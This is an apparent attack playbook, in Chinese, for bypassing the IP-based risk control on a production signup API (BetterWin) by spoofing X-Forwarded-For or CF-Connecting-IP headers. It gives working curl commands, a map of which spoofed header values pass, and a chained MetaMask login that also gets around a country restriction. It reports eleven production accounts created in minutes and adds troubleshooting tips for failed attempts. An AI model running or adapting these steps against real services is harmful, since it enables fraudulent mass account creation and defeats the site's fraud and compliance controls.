# BetterWin 生产 signup IP 风控 70105 IP_RESTRICTED 被 X-Forwarded-For / CF-Connecting-IP 绕过

## 0. 指纹与前提

- 目标形态：SPA 前端（`www.<域>`，Cloudflare 前置）+ 独立用户域 API `https://api.<域>/api/v1/user/*`。
- 响应信封：`{"success":bool,"errors":{"code":int,"statusCode":int,"name":"...","message":"..."}}`（Node/Express 风格），注册成功体里带 `data.accessToken` / `data.sessionId` / `data.result.userDetails`。
- 数据层指纹：`users.userDetails.ipAddress` / `loginIpAddress` 为 PostgreSQL **inet** 类型（错误回显可直证）。
- **受限基线**：匿名注册被
  `HTTP 409 LEN≈246 {"errors":{"code":70105,"statusCode":409,"name":"IP_RESTRICTED","message":"Ip or Device is restricted"}}`
  拦下 —— 这是本打法的入口判据。
- 前置条件：
  - 零账号 / 零 Cookie / 无任何凭据；
  - `curl -sk --noproxy '*'` 直连（走平台代理会改写源 IP，结论必然失真）；已知源站 IP 时用 `--resolve api.<域>:443:<origin_ip>` 钉源站；
  - 必须带 `Origin: https://www.<域>` 与 `Referer: https://www.<域>/`（部分子域缺这两个头会被 CF 403 / 4559B "Attention Required"）；
  - 每轮换一个全新邮箱（无需真实可收信），口令自定强口令即可。

## 1. 决定性阴阳对照（同 URL、同 body 模板，唯一变量 = 一个请求头）

```bash
H=api.<域>; IP=<origin_ip>; O='https://www.<域>'
BASE=(-sk --noproxy '*' --resolve "$H:443:$IP"
      -H "Origin: $O" -H "Referer: $O/" -H 'Content-Type: application/json')

# A 档 · 基线（不带头）
curl "${BASE[@]}" -X POST \
  --data '{"email":"probe_a@example.com","password":"<REDACTED>","phone":"13900000001"}' \
  "https://$H/api/v1/user/signup" -w '\nHTTP=%{http_code} LEN=%{size_download}\n'
# → HTTP=409 LEN=246
#   {"success":false,"errors":{"code":70105,"statusCode":409,"name":"IP_RESTRICTED","message":"Ip or Device is restricted"}}

# B 档 · 主判据：同上 body 只加一个 X-Forwarded-For
curl "${BASE[@]}" -H 'X-Forwarded-For: 191.36.10.20' -X POST \
  --data '{"email":"probe_b@example.com","password":"<REDACTED>","phone":"13900000002"}' \
  "https://$H/api/v1/user/signup" -w '\nHTTP=%{http_code} LEN=%{size_download}\n'
# → HTTP=200 LEN≈2221
#   {"success":true,"data":{
#      "accessToken":"<JWT，约 372 字节，已脱敏>",
#      "sessionId":"<uuid>","accountStatus":"active","emailVerificationRequired":false,
#      "result":{"id":"25673","userDetails":{"ipAddress":"191.36.10.20",
#                 "loginIpAddress":"191.36.10.20","affiliateId":"1"}}}}
```

判据：**同一个端点、同一份 body，只多一个请求头，HTTP 码从 409 翻成 200 并下发完整 Bearer 会话** ⇒ IP 风控读的是这个头的值。

## 2. 信任面定位（到底吃哪些头、是吃“头”还是吃“值”）

分别单发（其余不变）：

| 注入的头 | 结果 | 结论 |
|---|---|---|
| `X-Forwarded-For: 191.36.10.20` | **200** + token | 采信 |
| `CF-Connecting-IP: 191.36.10.20` | **200** + token | 采信 |
| `X-Forwarded-For: 10.0.0.5`（内网段） | **200** + token | 不查是否公网/是否内网 |
| `X-Forwarded-For: 177.10.20.30` | **200** + token | 任取非受限地区 |
| `X-Forwarded-For: 1.2.3.4, 191.36.10.20`（多值） | **200** + token | 多值串也过 |
| `X-Forwarded-For;`（**空值头**） | **200** + token | 空值走不受限缺省分支 |
| `X-Forwarded-For: <我方真实出口 IP>` | **409** 70105 | **关键反证：判定用的是头里的“值”，不是“头存在与否”** |
| `X-Real-IP` / `X-Client-IP` / `True-Client-IP` | 均 **409** 70105 | 这三类头不被采信，别浪费时间 |

## 3. 伪造值不仅放行，还被持久化（坐实“客户端可控头 = 服务端认定的客户端 IP”）

```bash
# 送一个非 IP 字符串进去
curl "${BASE[@]}" -H 'X-Forwarded-For: not-an-ip' -X POST \
  --data '{"email":"probe_c@example.com","password":"<REDACTED>","phone":"13900000003"}' \
  "https://$H/api/v1/user/signup" -w '\nHTTP=%{http_code} LEN=%{size_download}\n'
# → HTTP=500 LEN=301
#   {"success":false,"errors":{"code":60101,"statusCode":500,"name":"INTERNAL_ERROR",
#     "message":"Handler SignupService failed: invalid input syntax for type inet: \"not-an-ip\""}}
```

⇒ 头值被直接送进 PostgreSQL 的 inet 列做类型转换，服务端确实把这个头当作客户端 IP 落库。正常注入下：

- 注册 200 响应里 `data.result.userDetails.ipAddress` 与 `loginIpAddress` **均等于注入值**，`metadata.deviceInfo.ipAddress` 同；
- 用该 token 打 `GET /api/v1/user/user-detail` → **200 / LEN≈11643**，`userDetails.ipAddress` / `loginIpAddress` 仍是注入值，`active=true`、`wallets=15` ⇒ 会话真实可用。

## 4. 阴性对照（排除“这个端点本来就全放行”）

- `GET /api/v1/user/user-detail` 不带 token → **401 / 50104 TOKEN_INVALID**
- `POST /api/v1/user/login` 不存在账号 → **404 / 70106 USER_NOT_EXISTS**
- `POST /api/v1/user/check-user-address` 非法地址 → **400 / 70128 INVALID_BLOCKCHAIN_ADDRESS**；空 body → **400 / 40101 INVALID_INPUT**
- `POST /api/v1/user/check-user-address` 合法地址但**不带 XFF** → **409 / 70105**

⇒ 70105 是逐请求真实判定，不是全局兜底页/静态页；绕过是“改了判定输入”，不是“鉴权整体不存在”。

## 5. 该绕过顺带解锁的下游能力（同一条链实测）

同一套伪造 XFF 直接打通生产 MetaMask 钱包登录链（零凭据、可反复复制）：

1. `POST /api/v1/user/check-user-address {"ethereumAddress":"0x<自建测试钱包>"}`
   - 无 XFF → 409/70105；带 XFF → **200** `{"data":{"nonce":"<uuid>#<ts>"}}`
2. 本地做 EIP-191 `personal_sign(" \n Nonce : <nonce>")`（python secp256k1 自签即可）
3. `POST /api/v1/user/login-with-metaMask {"ethereumAddress":"0x<...>","signedMessage":"<sig>","country":"<CC>"}`
   - `country=US` → **403 / 70109 COUNTRY_RESTRICTED**（这是另一套国家门，与本绕过无关）
   - `country=BR` → **200** `{"pendingMetaMaskLoginToken":"<token>"}`
4. `POST /api/v1/user/metamask-complete-login {"email":"<任意未注册邮箱>","pendingMetaMaskLoginToken":"<token>"}`
   → **200** 下发 accessToken（实测 user.id=25678、`emailVerified=false`、`active=true`、`verificationMethod=metamask_verification`）

批量造号：同一模板 + 不同 XFF，**8 分钟内连续创建 id 25671–25681 共 11 个 active 生产账号**，全部 200 且下发 token，无验证码、无邮件确认、无频控。

## 6. 判据速记

| 请求 | 期望 | 含义 |
|---|---|---|
| 无 IP 头 signup | 409 / 70105 / LEN≈246 | 受限基线成立 |
| 加 XFF 或 CF-Connecting-IP | 200 + accessToken + userDetails.ipAddress=伪造值 | **主判据命中** |
| XFF = 自己真实出口 IP | 409 | 取值不取头（证伪条件已排除） |
| XFF = not-an-ip | 500 / 60101 inet 语法错 | 头值直落 PostgreSQL，坐实信任面 |
| X-Real-IP / X-Client-IP / True-Client-IP | 409 | 信任面仅两个头 |
| 带 token 打 user-detail | 200 / ≈11.6KB | 会话真实可用，不是“假 200” |

## 7. 失败时的常见原因

1. **走了代理**：未加 `--noproxy '*'` → 出口 IP 被改写，XFF 与真实 IP 互相打架，得到 409/403 假阴性。本族第一假阴性来源。
2. **缺 `Origin` / `Referer`**：被 Cloudflare 拦成 403 / 4559B "Attention Required"，看起来像“打不进去”；补头后重试 2–4 次。
3. **只试了 X-Real-IP / X-Client-IP / True-Client-IP**：这三个恒定 409，不要据此收口“不可绕过”。
4. **XFF 填了自己的真实出口 IP**：必然 409 —— 这恰好是证伪条件，不是失败。
5. **邮箱重复**：同邮箱二次注册会报业务错误，每发换新邮箱。
6. **token 用不了**：该站会话单活，账号若再执行一次 login，旧 accessToken 立刻 401；下游使用前先 `GET /api/v1/user/user-detail` 验活。
7. **把 70111 ACCOUNT_NOT_ACTIVE 当同一绕过面**：那是账号状态维度，加 XFF 不复活（实测仍 403/70111），别混为一谈。

## 8. 影响与边界（不夸大）

- 成立：生产 signup / check-user-address 的 IP 风控（含 70105 IP_RESTRICTED）**完全建立在验证者可控的 X-Forwarded-For / CF-Connecting-IP 之上**。任意匿名者填一个非受限地区 IP（或任意内网段、或空值）即可绕过，无限注册并拿到有效 Bearer 会话。
- 落地危害：伪造值被写入 `users.userDetails.ipAddress` 等 inet 字段 → 污染注册地理画像、污染“一账号一 IP / 同 IP 归因”、污染风控与合规留痕；结合 MetaMask 链可产出零凭据、可批量复制的生产会话。
- 未主张：XFF 非 IP 字符串只触发 500 参数转换报错（未验证可注入，报错来自参数化 inet 转换失败）；未主张 70111 等账号状态门可被同一手法绕过。